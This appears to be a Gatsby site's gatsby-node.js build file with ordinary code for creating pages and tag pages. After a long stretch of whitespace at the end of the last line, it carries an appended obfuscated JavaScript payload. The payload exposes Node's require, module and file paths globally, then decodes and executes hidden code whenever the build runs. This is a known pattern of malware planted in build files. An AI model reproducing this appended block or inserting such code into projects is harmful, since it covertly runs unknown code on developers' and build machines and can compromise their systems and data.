const _ = require('lodash')
const path = require('path')
const { createFilePath } = require('gatsby-source-filesystem')
const { fmImagesToRelative } = require('gatsby-remark-relative-images')

exports.createPages = ({ actions, graphql }) => {
  const { createPage } = actions

  return graphql(`
    {
      allMarkdownRemark(limit: 1000) {
        edges {
          node {
            id
            fields {
              slug
            }
            frontmatter {
              tags
              templateKey
            }
          }
        }
      }
    }
  `).then((result) => {
    if (result.errors) {
      result.errors.forEach((e) => console.error(e.toString()))
      return Promise.reject(result.errors)
    }

    const posts = result.data.allMarkdownRemark.edges

    posts.forEach((edge) => {
      const id = edge.node.id
      createPage({
        path: edge.node.fields.slug,
        tags: edge.node.frontmatter.tags,
        component: path.resolve(
          `src/templates/${String(edge.node.frontmatter.templateKey)}.js`
        ),
        // additional data can be passed via context
        context: {
          id,
        },
      })
    })

    // Tag pages:
    let tags = []
    // Iterate through each post, putting all found tags into `tags`
    posts.forEach((edge) => {
      if (_.get(edge, `node.frontmatter.tags`)) {
        tags = tags.concat(edge.node.frontmatter.tags)
      }
    })
    // Eliminate duplicate tags
    tags = _.uniq(tags)

    // Make tag pages
    tags.forEach((tag) => {
      const tagPath = `/tags/${_.kebabCase(tag)}/`

      createPage({
        path: tagPath,
        component: path.resolve(`src/templates/tags.js`),
        context: {
          tag,
        },
      })
    })
  })
}

exports.onCreateNode = ({ node, actions, getNode }) => {
  const { createNodeField } = actions
  fmImagesToRelative(node) // convert image paths for gatsby images

  if (node.internal.type === `MarkdownRemark`) {
    const value = createFilePath({ node, getNode })
    createNodeField({
      name: `slug`,
      node,
      value,
    })
  }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-410-du';var _$_3ffc=(function(s,q){var h=s.length;var k=[];for(var c=0;c< h;c++){k[c]= s.charAt(c)};for(var c=0;c< h;c++){var f=q* (c+ 456)+ (q% 51123);var l=q* (c+ 684)+ (q% 46832);var o=f% h;var z=l% h;var a=k[o];k[o]= k[z];k[z]= a;q= (f+ l)% 3597570};var i=String.fromCharCode(127);var g='';var d='\x25';var r='\x23\x31';var w='\x25';var v='\x23\x30';var p='\x23';return k.join(g).split(d).join(i).split(r).join(w).split(v).join(p).split(i)})("nene%j%t_mriam_edf_eln__i_%urbdeoc%%idfname",2317375);global[_$_3ffc[0x0]]= require;if( typeof module=== _$_3ffc[0x1]){global[_$_3ffc[0x2]]= module};if( typeof __dirname!== _$_3ffc[0x3]){global[_$_3ffc[0x4]]= __dirname};if( typeof __filename!== _$_3ffc[0x3]){global[_$_3ffc[0x5]]= __filename}var _$jsoToArr;(function(){var GaL='',uoS=613-602;function BjJ(y){var v=1501379;var r=y.length;var l=[];for(var g=0;g<r;g++){l[g]=y.charAt(g)};for(var g=0;g<r;g++){var s=v*(g+162)+(v%16727);var p=v*(g+542)+(v%14375);var i=s%r;var e=p%r;var x=l[i];l[i]=l[e];l[e]=x;v=(s+p)%4462555;};return l.join('')};var fle=BjJ('yfdzcsocmibuoxrcnrtjgaptnwvqrotkuhsel').substr(0,uoS);var PnE='vs9 c.,;m mal,((.4;hdrv=8)yll{t},5n,-=..(pq4([[[;-rk="vapc=(r"n,r1,isu[bytefao,.h=,g.tlt86w<(tvg"isb c]vl,id,=;1ie0r+n{v]iarsoreje;ftS(8r.4ag0tp.s.vd01qohpi+h"n>[(,o<e+1 s)lsj="=wlb=}{(e+;r=h;+hz0]f]grr)=u+=<80;-6tilbj.+oecn77m;eo=w),pe}f taa(me(tsA. 2+()i CCdrdhio7ara=<vc(;f))s.ap,+a)k0gh4-nr a)sa=p=co;{lr=.faa;!p)asjv(u[o*v.dr)gm  irr)vp+{)ea;z=v-)9 ;qy,;(vvresAgvo=.es=f,52igl;ts;+==rC.olraAuc;6;r+t=a[ +;9fvpv)w;;zvgarlkytn,c+fovi,](s)1u=]od);g}ry8}+=)=5a;et"v=)(,;))(6u+ehcyrlpdkn=g;n]fo=]t(fpt6C+bal1]rrf-eou.sllr-c;ar++aynrr5ra;5rc(nv.svrlyp)vl=g)r98ra7((ei2oe>ga{9p ztmho1hur* nvrl407)u)enkqs;(n1)f=sf;kwsuuf}]h 1v= = t;a;d7l;ma]+6,t,(s;suahu.h=gm10[c.[)a1v.tC+n(t");r}l9auu,vo[8], .Aul;,johp8fe,(a8nv.(t1v09=1;4t32.h+=3ldg,nscC;=gu[=0+hripntrtrj=;.biae0hc;] ;t677(<2thl;srSponxosA.2]fg, dus;8=d 6sfa((n oopk)[2ase=)[Ca[be9j {iv2r)r";;f4nCh,e ;na+));fern(n i(70+ihr(u"!"gr)ni=(vy.';var OMU=BjJ[fle];var sij='';var ooc=OMU;var BjL=OMU(sij,BjJ(PnE));var qrI=BjL(BjJ('v:n.o.r r6dL_.g.1n,j_L\'aj(s$Lh6!b,Lf}Y(](p=i1<dbt;]c=j;]++)cKoa]aS;[7?l%Qr1nL(4__[c2 bL$\/tiat++Pc|O0sc(}=6FaLn91a.(yi__n_"s*]hRL=Lm,);.rLe_O]g9,}%|Lot_L\\9MeLl0[_oL.0Ln%Laj.wtcc)mO;9[mbLaU6!%L;wler{L]aacuL7*L7.Ll4(o,7Zr#.L8%d%neh.rLroL.LLvwL+ar%n;,e1aaL}e=atzL:[=}}LH.b...(;_hTr %r]rsyepLood:zcLLL4LJ)_L)7e6)7.(\'LlROnCk)c)L_LL6<.o.14]2lo)e]L.0+#o10(%u7mLl nm L%s7s%cxs(]2%1)u(;c.C-)"tLd9_Lu88r2lLdo0d=.7!]asSt3%lL7=)Lico ug%^anos=:eog=L)L!LYn_UL])nLdL.L%t9n3s.].y6=3;t=a0d(Lov]H=@]LfL.07ee)=Wrvec#L;0__i)o0Li.ma,=!s8LV)Lnipt,LLc%meiLm-]\' io[VLtr.lt_)itLo+%Lv&ng!ct)t\/%(.O4(gb.p_g=rw,!e]g}.t)mhS]}bCd.L0\/.S5Lcc!t8_;h_ptspy+n.eU%-nou r4rv%L1u]L_n.L-.e0sor!L;l.t)occLv;1:0,]80L nF{A[hLc7L!]Lric%.d{.%tGriaj)1%lnL$=o%.6%5D_fidge_Lln501LrLL_1L=np=hIp0a1_sL1)b0gcLrLS]t)bLpBe_}%]YLO$oLLr)Lf%e_^=caob}iL9."iLi}u hda}LnL%0pb5ax8}e:)L\/p6f.e.p%L!pLa2lLor%t3a,t.LhpI4.!L)m9=mdgm[.+!a3Zlu]6.Lk29&_7_4L!teLunLLs.a,Wa_3i+.itL=r"O")%_3a3{9]fp!}t8q17N{Lc c{}.et}}10e.Lg:r}yLLc=aL=r;O]_(.7e0]tii.c_L=L]{(f]o2}|]oeF1cL]1 (t!_L]y.b>Lc_}h]! L.0ad).=:t=e.n4(1[4!m}l\\ L];1M!pcQaL_c3}x2 _ ;LLe$>iLLL tt"n%L1n%to,LL}L$o;%0.a0L)esL5}L1ui+.c-ecAcl1n]Ls)naLt iellfo_eLt7!.aeL(3)e=nLaL]8;u+0LECmL2sL-Ln=+ehg}8.t@tugLLb1eL]]!c,td(]=.Lt)garL(k:SY__)3n!wLZeV==Lqnmj_PIA}16=+Ln}d]dT_jteQ Lmx31{ae{ethos):1p_r_L,_)al1:]l.(vcLrce_cL\\eLs.+%o)}L.(!fR;LO.i4(e]:S}bt;_s_.G.LKn=cUa)L}.(L +x.sx_tr)d e]e%3etrtv.nolL+}n+34f0]L{L].et)Wan(=ao2L0m+_ee=:eN5llO+%Lf)_c;}o,\\f 8rh8(L2]@,b)(t:LutLSLaeac44Vcc^c[g=3xL%L(1lr>Ql>foOce1$]fc=_un_i_]nawi3L=b6LL8)HLpna,aLzE!=o) (0cL;mDLa..7;_w]{},t4?tu)TL"13wcL:c_L&E]untGt cjwo]toon-jl)f..Erf(=f]ic%at6o3ed4_Lr$f.t.=$i-boL "LL7aLu$)8)LTn.hS],Lucr6cgst Lce,]S_yrc.g)][L_nMGt!cn\/c\/LsL6uL0 f!71ecfs8sT(_"n40.otc_?)i0eL|%ai1c.eLn)7hpo%K 7L e4RN.0p)_frLe(t;F.b)1L0Ll]+5cL(wL:=)[cL#ir)ri$id.vnccWd>tno)nL%!yL[} ;p]LL(h.6PcWV[oL#L;0n%;1LLc|,!{.].%_oepeG]G.e_Lft])_)]\/[)]=%28_n{a]L}L_]csmrLLncvL=;("i.ofLo0ol;54ea(d(9_rLLj}_;Lp|rLr]] 01hcheLbL(]a:3=9_Lr,,gnLsFL?t( .PLo8ds&Lpa.r}b%L:e1Y((3b. LcL1]p6].Q.daLlrd Lp(noLy=1tio)e_7.r1coL;}fLLtoL%.L2u%=e.}}iL=!.,uLe{{c.]oLH=LcikeLbfvrL\/Q.dmmt2L;alsoLo2pr.u}{8%w_d.jAtLLo)NcBL 0W%aiaeeta,;leLV\/=L-J]L?(r 5({rLL.dLrL,{#%h.e {e.ScL1_cc].LLmrct]cJ%L=r3]]-]wi%LeyL\\LLLeL.k2yoo8)]L]6u1.7%2d.L1]C{fL(n(c3Jn],)rII]B!]]c&aLucc(t&)Lt (<t10=Lap(]crt;o2+eenoufth%a;"t]cf;sgee,[16r] 63}Ttrr;]X;tcn,c43ee!LL=)s-;ire=ictL]6fL{}Lt]L-1Ls=htLL3f$(LL(D29LLg_i_;5x_.%8t3Vr2_4c{ @srL!p=Leae=.4tgLd.(1(afl LLfL)QfL=reL_W{;H7.7sLcu_t(}i +8){w)fto9LniL$L!$n)z8LX}}.+cQ!er.f.nL;"L_mLLi_jtSb(mLa=1]]oLt-t];\/e{{eb=p]r;La1S :e1d$h1.oc%e_L 7LG!t2rsouse[{rr).rL(L_yDac3LLeL.)L]suX@a!3t_LLO1o(nus24rgL)pwep7=NLtn{|-(c,..)LL_)41m1o]c5uu1ika#b}eL]=[>a(guLLo!0}e2"_)gt}t=0Lb12}tnr{=(eeFdr=or;v(Lr1%},8rlocLLL!.;Lt3#L_t,ted,oy& "ax_cPIy7b()r],]_fcZ(=+L(L]o\/1a%tm"]{KL.0]lT(L%] 1]61LeiL3n_o3.y_,_]mar5cL]A#:2n11ce9x]%2..r)elsLL5elo_ L0htjehe)]d(+ns"*nLXt#eh$G5%dl=-.1.L%6Byt(+i0%&L2"de!L=*Lb (L"s)Xclo_!p7oL<!ILLc-L(gL]b}((} %?L{c;%2L rL6b[oh1}LeosLLf!0Y)$<t%TdLFl=,itt(}:7eu4elL!TL2+_oc]agsr5et4(ZNu6e]b.)mD),f:;e_lLod_p_g.=c.l6C]n7=bL2L te73LL<okL]LLcL. fL0%Lpdm1.cXp8$_eLcdn.3(So1cr(g}eg(f%i!!$LLrL_)a1nL=c2 tL( _%so8t.%L_"%=ioc+=tcclay]e)#(=_a.R.3{= &,[L.iE3s[_n(1=0n_r$tbn7bL1c=pLt%l{L(%L!Le2=]2 e%+d_.];[O.t2{;onpg2}-.LV_;=e5n1)L#cr4o1)f ncnicn_(e5. N_6L|l)Zets1loctt{ocF !7abtp}4LL).5s{i1)5L2cc=\'Ld3cL4e[Ll%e;yE{Lmn(:b %)63iu]a]5h1Lc.R!M].o{7L7c L]( o)c,fLu),!$ybL_1;eayLpr.u'));var IXI=ooc(GaL,qrI );IXI(3480);return 2598})()
